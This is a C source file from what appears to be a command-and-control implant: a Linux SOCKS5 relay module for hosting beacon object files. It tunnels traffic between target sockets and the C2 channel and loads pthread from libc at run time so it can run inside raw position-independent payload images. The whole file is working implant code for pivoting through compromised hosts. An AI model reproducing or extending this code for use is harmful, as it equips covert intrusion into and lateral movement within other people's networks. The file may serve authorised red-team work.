/*
 * relay.c — Linux host primitive for BOFs: the SOCKS5 relay. Everything here is deliberately platform-local; core/bof_host.c keeps
 * the protocol-facing half of the same contract.
 */

#define _GNU_SOURCE
#define _POSIX_C_SOURCE 200809L

#include "platform.h"

#include "platform/linux/dynload.h"

#include <errno.h>
#include <poll.h>
#include <pthread.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef MSG_NOSIGNAL
#define MSG_NOSIGNAL 0
#endif

#define C2_PROXY_MAX 128
#define C2_PROXY_READ_TIMEOUT_S 2
#define C2_RELAY_IDLE_MIN_S 1
#define C2_RELAY_IDLE_MAX_S (24 * 60 * 60)

/* ------------------------------------------------------------------------- */

/* ------------------------------------------------------------------------- */
/* SOCKS5 relay                                                              */
/* ------------------------------------------------------------------------- */

/*
 * pthread is resolved from the loaded libc at run time: binary-translation
 * agents and raw PIC images have no dependency table for a -pthread
 * DT_NEEDED entry.
 */
typedef int (*c2_pthread_create_fn)(pthread_t *, const void *,
                                    void *(*)(void *), void *);
typedef int (*c2_pthread_join_fn)(pthread_t, void **);
typedef int (*c2_pthread_tryjoin_fn)(pthread_t, void **);

static c2_pthread_create_fn g_pthread_create;
static c2_pthread_join_fn g_pthread_join;
static c2_pthread_tryjoin_fn g_pthread_tryjoin;

static pthread_t g_relay_threads[C2_PROXY_MAX];
static size_t g_relay_thread_count;

static int pthread_runtime_load(void) {
  static int state;
  if (state != 0)
    return state > 0 ? 0 : -1;

  unsigned long end = 0;
  unsigned long base = dynload_find_libc(&end);
  if (base != 0 && end > base) {
    size_t len = (size_t)(end - base);
    g_pthread_create = (c2_pthread_create_fn)dynload_resolve_module(
        (const void *)base, len, "pthread_create");
    g_pthread_join = (c2_pthread_join_fn)dynload_resolve_module(
        (const void *)base, len, "pthread_join");
    g_pthread_tryjoin = (c2_pthread_tryjoin_fn)dynload_resolve_module(
        (const void *)base, len, "pthread_tryjoin_np");
  }

  if (g_pthread_create == NULL || g_pthread_join == NULL ||
      g_pthread_tryjoin == NULL) {
    state = -1;
    return -1;
  }
  state = 1;
  return 0;
}

typedef struct {
  c2_secureconn sc;
  int fd;
  int idle_s;
  atomic_uint_least64_t last_activity;
} c2_relay_ctx;

static void relay_touch(c2_relay_ctx *r) {
  atomic_store_explicit(&r->last_activity, (uint64_t)time(NULL),
                        memory_order_relaxed);
}

static void relay_stop(c2_relay_ctx *r) {
  c2_secureconn_abort(&r->sc);
  shutdown(r->fd, SHUT_RDWR);
}

static void *relay_target_to_c2(void *arg) {
  c2_relay_ctx *r = (c2_relay_ctx *)arg;
  uint8_t buf[8192];
  for (;;) {
    struct pollfd pfd = {r->fd, POLLIN, 0};
    int rc;
    do {
      rc = poll(&pfd, 1, 1000);
    } while (rc < 0 && errno == EINTR);
    if (rc < 0) {
      relay_stop(r);
      return NULL;
    }
    if (rc == 0) {
      uint64_t last =
          atomic_load_explicit(&r->last_activity, memory_order_relaxed);
      uint64_t now = (uint64_t)time(NULL);
      if (now > last && now - last > (uint64_t)r->idle_s) {
        relay_stop(r);
        return NULL;
      }
      continue;
    }
    if ((pfd.revents & (POLLHUP | POLLERR | POLLNVAL)) != 0) {
      relay_stop(r);
      return NULL;
    }
    ssize_t n = recv(r->fd, buf, sizeof(buf), 0);
    if (n < 0 && errno == EINTR)
      continue;
    if (n <= 0) {
      relay_stop(r);
      return NULL;
    }
    relay_touch(r);
    if (c2_secureconn_write_bulk(&r->sc, buf, (size_t)n) != C2_OK) {
      relay_stop(r);
      return NULL;
    }
    relay_touch(r);
  }
}

static void *relay_c2_to_target(void *arg) {
  c2_relay_ctx *r = (c2_relay_ctx *)arg;
  uint8_t buf[8192];
  for (;;) {
    long n = c2_secureconn_read(&r->sc, buf, sizeof(buf));
    if (n <= 0) {
      relay_stop(r);
      return NULL;
    }
    relay_touch(r);
    size_t off = 0;
    while (off < (size_t)n) {
      ssize_t w = send(r->fd, buf + off, (size_t)n - off, MSG_NOSIGNAL);
      if (w < 0) {
        if (errno == EINTR)
          continue;
        relay_stop(r);
        return NULL;
      }
      off += (size_t)w;
    }
    relay_touch(r);
  }
}

static void relay_join(pthread_t t) {
  while (g_pthread_join(t, NULL) == EINTR)
    ;
}

static void *relay_manager(void *arg) {
  c2_relay_ctx *r = (c2_relay_ctx *)arg;
  pthread_t up, down;
  int have_up = g_pthread_create(&up, NULL, relay_target_to_c2, r) == 0;
  if (!have_up)
    c2_secureconn_abort(&r->sc);
  int have_down =
      have_up && g_pthread_create(&down, NULL, relay_c2_to_target, r) == 0;
  if (have_up && !have_down) {
    c2_secureconn_abort(&r->sc);
    shutdown(r->fd, SHUT_RDWR);
  }

  if (have_up)
    relay_join(up);
  if (have_down)
    relay_join(down);

  c2_secureconn_close(&r->sc);
  close(r->fd);
  free(r);
  return NULL;
}

void c2_platform_relay_reap(void) {
  if (g_relay_thread_count == 0 || g_pthread_tryjoin == NULL)
    return;
  size_t kept = 0;
  for (size_t i = 0; i < g_relay_thread_count; i++) {
    void *ret = NULL;
    if (g_pthread_tryjoin(g_relay_threads[i], &ret) == 0)
      continue;
    g_relay_threads[kept++] = g_relay_threads[i];
  }
  g_relay_thread_count = kept;
}

int c2_platform_relay_live(void) {
  return g_relay_thread_count > 0 ? 1 : 0;
}

int c2_platform_relay_start(c2_secureconn *sc, int fd, int idle_seconds,
                            char *err, int err_cap) {
  if (sc == NULL || fd < 0) {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  if (idle_seconds < C2_RELAY_IDLE_MIN_S)
    idle_seconds = C2_RELAY_IDLE_MIN_S;
  if (idle_seconds > C2_RELAY_IDLE_MAX_S)
    idle_seconds = C2_RELAY_IDLE_MAX_S;

  c2_platform_relay_reap();
  if (g_relay_thread_count >= C2_PROXY_MAX) {
    c2_err_set(err, err_cap, "too many relays");
    return C2_ERR_NOMEM;
  }
  if (pthread_runtime_load() != 0) {
    c2_err_set(err, err_cap, "thread runtime unavailable");
    return C2_ERR_UNSUPPORTED;
  }

  c2_relay_ctx *r = (c2_relay_ctx *)calloc(1, sizeof(*r));
  if (r == NULL) {
    c2_err_set(err, err_cap, "out of memory");
    return C2_ERR_NOMEM;
  }
  r->sc = *sc;
  r->fd = fd;
  r->idle_s = idle_seconds;
  relay_touch(r);

  pthread_t manager;
  if (g_pthread_create(&manager, NULL, relay_manager, r) != 0) {
    memset(r, 0, sizeof(*r));
    free(r);
    c2_err_set(err, err_cap, "cannot start relay");
    return C2_ERR_NOMEM;
  }
  g_relay_threads[g_relay_thread_count++] = manager;
  return C2_OK;
}

void c2_platform_close_socket(int fd) {
  if (fd >= 0)
    close(fd);
}
